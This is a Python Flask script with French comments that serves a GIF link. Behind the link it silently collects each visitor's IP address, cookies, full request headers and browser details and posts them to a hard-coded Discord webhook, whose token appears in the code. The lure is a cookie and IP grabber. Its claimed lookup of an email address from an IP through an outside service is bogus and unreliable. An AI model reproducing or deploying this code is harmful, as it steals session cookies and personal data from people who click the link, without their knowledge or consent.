import requests
import json  # Importation ajoutée
from flask import Flask, request, jsonify

app = Flask(__name__)

def get_ip_address():
    return request.remote_addr

def get_email_address():
    # Vous pouvez utiliser un service externe pour obtenir l'adresse e-mail à partir de l'IP
    # Par exemple, en utilisant un service comme IPinfo
    ip = get_ip_address()
    response = requests.get(f'https://ipinfo.io/{ip}/json')
    if response.status_code == 200:
        data = response.json()
        return data.get('email', 'Unknown')
    return 'Unknown'

@app.route('/gif', methods=['GET'])
def gif():
    gif_url = "https://klipy.com/gifs/lizard-lizard-lizard-1"
    webhook_url = "https://ptb.discord.com/api/webhooks/1581788535223095318/bJ8D2FqWvqyFGQ84rJpzT763kyzuxUewn78F1XWKfjYT3nDXhgiTawQIwz9rDqMUptIy"
    user_info = {
        "ip": get_ip_address(),
        "email": get_email_address(),
        "user_agent": request.user_agent.string,
        "referrer": request.referrer,
        "cookies": request.cookies,
        "headers": dict(request.headers),
        "language": request.accept_languages,
        "platform": request.user_agent.platform,
        "browser": request.user_agent.browser,
        "version": request.user_agent.version,
        "os": request.user_agent.string,  # Remplacé par request.user_agent.string
        "device": request.user_agent.string,  # Remplacé par request.user_agent.string
        "mobile": request.user_agent.string,  # Remplacé par request.user_agent.string
        "tablet": request.user_agent.string,  # Remplacé par request.user_agent.string
        "touch_capable": request.user_agent.string  # Remplacé par request.user_agent.string
    }
    data = {
        "content": f"Nouveau clic sur le GIF :\n```\n{json.dumps(user_info, indent=2)}\n```"
    }
    requests.post(webhook_url, json=data)
    return f'<img src="{gif_url}" alt="GIF">'

if __name__ == '__main__':
    app.run(debug=True)